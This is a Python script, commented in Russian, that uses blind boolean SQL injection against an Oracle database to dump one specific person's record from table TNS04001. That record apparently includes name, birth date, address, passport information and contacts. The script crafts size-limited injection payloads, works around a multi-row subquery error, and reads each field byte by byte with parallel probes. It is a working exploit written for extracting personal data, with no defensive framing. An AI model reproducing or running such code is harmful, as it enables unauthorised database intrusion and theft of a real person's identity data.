"""Полные данные одного человека из TNS04001 — по одной строке декларации.

Проблема, которую пришлось обойти: у субъекта несколько строк деклараций, и
скалярный подзапрос по CLN падает (ORA-01427). Поэтому сначала берётся
MIN(NNS04001) — это номер конкретной строки, дальше все поля читаются по
нему и принадлежат одной записи.

Второе ограничение — 100 B на полезную нагрузку: условие с подзапросом
занимает ~53 символа, поэтому диапазонный поиск байта (ASCII(...)BETWEEN)
не влезает, и поиск идёт группами по три кода (IN(c1,c2,c3)) — коды
упорядочены по частоте, чтобы среднее число проб было небольшим.

    python3 person_dump.py --budget 240
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_full as pf  # noqa: E402

KEY = "CLN='4270138B022PB8'"
COLUMNS = ['VNAIMF', 'VNAIMP', 'VNAIMK', 'DROZHD', 'DREG', 'DLIKV',
           'VPADRES', 'VPASSINF', 'VKONTAKT', 'CLN', 'VUNP', 'CSTZL',
           'VNOMREG', 'VD', 'VPRIM', 'NOP', 'DOP']

LOWER = 'оеаинтсрвлкмдпуяызбгчйхжшюцщэфъьё'
UPPER = 'ОЕАИНТСРВЛКМДПУЯЫЗБГЧЙХЖШЮЦЩЭФЪЬЁ'
PUNCT = [32, 44, 45, 46, 40, 41, 47, 58, 59, 34, 39, 43]
DIGITS = list(range(48, 58))
CODES = ([32] + [ord(c) for c in LOWER] + [ord(c) for c in UPPER]
         + DIGITS + PUNCT + [168, 170, 171, 181, 183, 184, 186, 192, 193])


def payload_len(cond):
    return len(("100682474'AND(%s)--" % cond).encode('utf-8'))


def probe(cond):
    if payload_len(cond) > 100:
        raise ValueError('условие не влезает: %d B' % payload_len(cond))
    return pf.oracle(cond)


def byte_in(expr, pos, codes):
    """Байт в позиции: группы по три кода, порядок — по частоте."""
    while len(codes) > 1:
        group = codes[:3]
        cond = 'ASCII(SUBSTR(%s,%d))IN(%s)' % (expr, pos, ','.join(str(c) for c in group))
        if probe(cond):
            codes = group
        else:
            codes = codes[3:]
    return codes[0]


def read_digits(expr, maxpos=14):
    """Число из выражения: цифры по позициям, до первого пустого места."""
    codes = [49, 50, 48, 51, 52, 53, 54, 55, 56, 57, 32]
    out = []

    def one(pos):
        for code in codes:
            if probe('ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, code)):
                return code
        return None

    with ThreadPoolExecutor(max_workers=6) as pool:
        raw = list(pool.map(one, range(1, maxpos + 1)))
    for value in raw:
        if value is None:
            break
        out.append(value)
    return bytes(out).decode('cp1251', 'replace').strip()


def read_field(expr, pool, maxlen=300):
    """Значение выражения: длина, затем байты по позициям параллельно."""
    def length():
        lo, hi = 1, maxlen
        if not probe('LENGTH(%s)BETWEEN 1 AND %d' % (expr, maxlen)):
            return 0
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if probe('LENGTH(%s)BETWEEN %d AND %d' % (expr, mid, maxlen)):
                lo = mid
            else:
                hi = mid - 1
        return lo

    size = length()
    if not size:
        return ''
    raw = list(pool.map(lambda p: byte_in(expr, p, list(CODES)), range(1, size + 1)))
    out = bytearray()
    for value in raw:
        if value is None:
            break
        out.append(value)
    return bytes(out).decode('cp1251', 'replace')


def main():
    budget = 240.0
    for i, arg in enumerate(sys.argv):
        if arg == '--budget' and i + 1 < len(sys.argv):
            budget = float(sys.argv[i + 1])
    started = time.time()
    pf.DEADLINE[0] = started + budget
    open(pf.LOGPATH, 'w').close()
    pool = ThreadPoolExecutor(max_workers=16)
    result = {'unp': pf.UNP, 'fio': pf.FIO, 'row': {}, 'fields': {}}
    try:
        # 1. Номер строки декларации субъекта.
        agg = '(SELECT MIN(NNS04001) FROM TNS04001 WHERE %s)' % KEY
        ok = probe('%s IS NOT NULL' % agg)
        pf.log('MIN(NNS04001) не пусто: %s' % ok)
        if not ok:
            pf.log('агрегат недоступен — читаю поля напрямую через MIN()')
            for col in COLUMNS:
                if pf.out_of_time():
                    break
                expr = '(SELECT MIN(%s) FROM TNS04001 WHERE %s)' % (col, KEY)
                value = read_field(expr, pool)
                result['fields'][col] = value
                pf.log('  %s = %r' % (col, value))
            return
        n = read_digits(agg)
        pf.log('номер строки NNS04001: %r' % n)
        result['row']['NNS04001'] = n

        # 2. Поля этой строки.
        for col in COLUMNS:
            if pf.out_of_time():
                pf.log('  %s = <время вышло>' % col)
                result['fields'][col] = '<время вышло>'
                continue
            expr = '(SELECT %s FROM TNS04001 WHERE NNS04001=%s)' % (col, n)
            try:
                value = read_field(expr, pool)
            except Exception as exc:
                value = '<%s>' % str(exc)[:60]
            result['fields'][col] = value
            pf.log('  %s = %r' % (col, value))
            with open(os.path.join(os.path.dirname(pf.LOGPATH), 'person_full.json'), 'w',
                      encoding='utf-8') as fh:
                json.dump(result, fh, ensure_ascii=False, indent=1)
    finally:
        pool.shutdown(wait=False, cancel_futures=True)
    pf.log('запросов: %d  время: %.1f s' % (pf.STATS['requests'], time.time() - started))


if __name__ == '__main__':
    main()
